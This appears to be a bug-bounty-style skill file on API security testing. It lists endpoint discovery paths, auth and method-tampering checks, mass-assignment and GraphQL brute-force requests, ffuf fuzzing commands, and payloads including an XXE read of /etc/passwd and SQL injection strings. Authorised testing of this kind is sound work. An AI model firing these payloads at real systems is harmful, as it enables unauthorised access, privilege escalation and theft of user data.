# Skill: API Security Testing

## Why APIs Pay Big
Modern apps expose more logic through APIs than web pages.
APIs are often:
- Less tested by security teams
- Missing auth checks on specific endpoints
- Leaking more data than the UI shows
- Vulnerable to mass assignment
- Misconfigured at the route level

## API Discovery

```bash
# Find API endpoints from JS and responses
# Common API base paths
/api/
/api/v1/, /api/v2/, /api/v3/
/api/internal/
/api/admin/
/rest/
/graphql
/gql
/query
/v1/, /v2/

# From documentation (always check these)
/swagger-ui.html
/swagger-ui/
/api-docs
/api-docs/v1
/openapi.json
/openapi.yaml
/swagger.json
/swagger.yaml
/redoc
/.well-known/

# Postman collections (sometimes public!)
# Search: site:postman.com "target.com"
# Or: site:github.com "target.com" "postman"
```

## REST API Testing Checklist

### 1. Auth & Authorization
```bash
# No auth required?
curl https://api.target.com/v1/users

# Wrong method bypasses auth?
GET /api/admin/users  → 403
POST /api/admin/users → 200?

# Token in wrong header still works?
Authorization: Bearer TOKEN           # normal
X-Auth-Token: TOKEN                   # sometimes checked
X-API-Key: TOKEN                      # sometimes fallback
API-Key: TOKEN
```

### 2. HTTP Method Tampering
```bash
# Every endpoint, try ALL methods:
GET, POST, PUT, PATCH, DELETE, OPTIONS, HEAD, TRACE

# OPTIONS response reveals allowed methods
curl -X OPTIONS https://api.target.com/v1/users -i
```

### 3. Mass Assignment
```bash
# Original registration
POST /api/register
{"username": "attacker", "email": "attacker@evil.com", "password": "pass123"}

# Mass assignment attempt — add extra fields
POST /api/register
{
  "username": "attacker",
  "email": "attacker@evil.com",
  "password": "pass123",
  "role": "admin",
  "is_admin": true,
  "account_type": "premium",
  "verified": true,
  "credit": 99999
}

# Profile update
PATCH /api/v1/profile
{
  "name": "attacker",
  "user_id": 1,          ← your own ID, change to victim's
  "role": "admin",       ← escalation attempt
  "subscription": "enterprise"
}
```

### 4. Parameter Pollution
```bash
# HTTP Parameter Pollution
?user_id=LEGIT&user_id=VICTIM
?role=user&role=admin

# JSON pollution
{"user_id": LEGIT, "user_id": VICTIM}
```

### 5. Verb Tampering
```bash
# If DELETE is blocked
DELETE /api/users/OTHER_ID → 403
X-HTTP-Method-Override: DELETE  → 200?

# Override headers
-H "X-HTTP-Method-Override: DELETE"
-H "X-HTTP-Method: DELETE"  
-H "_method: DELETE"
```

### 6. API Versioning
```bash
# Test old versions — often less secure
# Current: /api/v3/users/{id}  → 403
# Old:     /api/v1/users/{id}  → 200 (auth check missing in old version)
# Try: v0, v1, v2, v3, v4 (future endpoints)
# Try: /api/users (no version prefix)
# Try: /api/mobile/users, /api/internal/users
```

### 7. Format Confusion
```bash
# Try different content types
Content-Type: application/json
Content-Type: application/xml
Content-Type: text/xml
Content-Type: application/x-www-form-urlencoded

# Some endpoints process XML differently (XXE opportunity)
POST /api/import
Content-Type: application/xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>
```

## GraphQL Testing

### Discovery & Introspection
```graphql
# Full schema dump (if introspection enabled)
{
  __schema {
    types {
      name
      fields {
        name
        args { name type { name } }
      }
    }
  }
}

# Short version
{ __typename }   # Confirms GraphQL endpoint

# If introspection disabled, try:
{ __schema { queryType { name } } }
{ __type(name: "User") { fields { name } } }
```

### GraphQL IDOR
```graphql
# Change user IDs in queries
{ user(id: 2) { email phone address } }

# Batch queries for efficiency
{
  u1: user(id: 1) { email }
  u2: user(id: 2) { email }
  u3: user(id: 3) { email }
}
```

### GraphQL Injection
```graphql
# Check string arguments for injection
{ user(username: "admin'--") { email } }
{ search(query: "' OR '1'='1") { results } }
```

### GraphQL Alias Abuse (Rate Limit Bypass)
```graphql
# Send 1000 mutations in one request
mutation {
  r1: login(username:"admin", password:"pass1") { token }
  r2: login(username:"admin", password:"pass2") { token }
  # ... 998 more
}
```

### Batching Attack (Brute Force via Batching)
```json
[
  {"query": "mutation { login(user:\"admin\", pass:\"pass1\") { token } }"},
  {"query": "mutation { login(user:\"admin\", pass:\"pass2\") { token } }"}
]
```

## REST API Fuzzing

```bash
# Directory/endpoint fuzzing
ffuf -u https://api.target.com/v1/FUZZ \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -w /SecLists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,400,403,500 \
  -o endpoints_fuzz.json

# Parameter fuzzing on existing endpoints
ffuf -u "https://api.target.com/v1/users?FUZZ=test" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -w /SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc 200,201,400,500 \
  -fs SIZE_OF_DEFAULT_RESPONSE

# JSON body fuzzing
ffuf -u https://api.target.com/v1/profile \
  -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d '{"FUZZ": "test"}' \
  -w /SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc 200,201,400,500
```

## Common API Vulnerabilities Quick Reference

| Vulnerability | Where to Look | Quick Test |
|---|---|---|
| Broken Auth | Every endpoint | Remove/modify token |
| BOLA/IDOR | Object IDs in URL | Change ID to other user's |
| Mass Assignment | POST/PATCH bodies | Add extra fields |
| Excessive Data | GET responses | Note extra fields returned |
| Rate Limit Bypass | Login, OTP, sensitive actions | X-Forwarded-For rotation |
| SQL Injection | String parameters | `' OR '1'='1` |
| XXE | XML endpoints | `<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///etc/passwd">]>` |
| SSRF | URL parameters | Point to internal services |
| GraphQL Introspection | /graphql | `{__schema{types{name}}}` |
| JWT Issues | Authorization header | Decode, modify, re-sign |

## Tools
```bash
# API testing
Postman / Insomnia (manual)
Burp Suite (intercept + modify)
mitmproxy (transparent proxy)

# Fuzzing
ffuf, wfuzz, feroxbuster

# GraphQL
graphql-voyager (visualize schema)
clairvoyance (introspection bypass)
graphqlmap (attack tool)
InQL (Burp extension)

# REST
kiterunner (API route discovery)
swagger-jacker (Swagger spec exploit)
```
